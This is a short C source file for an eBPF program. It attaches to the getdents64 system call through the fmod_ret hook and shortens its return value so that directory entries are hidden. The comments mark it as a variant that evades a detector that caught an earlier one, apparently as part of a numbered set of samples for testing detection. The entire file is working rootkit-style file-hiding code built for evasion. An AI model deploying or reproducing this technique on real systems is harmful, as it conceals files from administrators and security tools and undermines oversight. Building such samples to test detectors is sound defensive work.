/* hide-deny/dirents variant — hide entries by shortening the getdents return via the fmod_ret
 * program type (NO helper). Same goal as getdents_reclen_merge (#36, caught). Evades. */
static unsigned long long (*bpf_get_current_pid_tgid)(void) = (void *)14;
__attribute__((section("fmod_ret/__x64_sys_getdents64"), used))
int dirents_fmod_ret(void *ctx){ (void)bpf_get_current_pid_tgid(); return 16 /*short count, drops tail entries*/; }
char _license[] __attribute__((section("license"), used)) = "GPL";
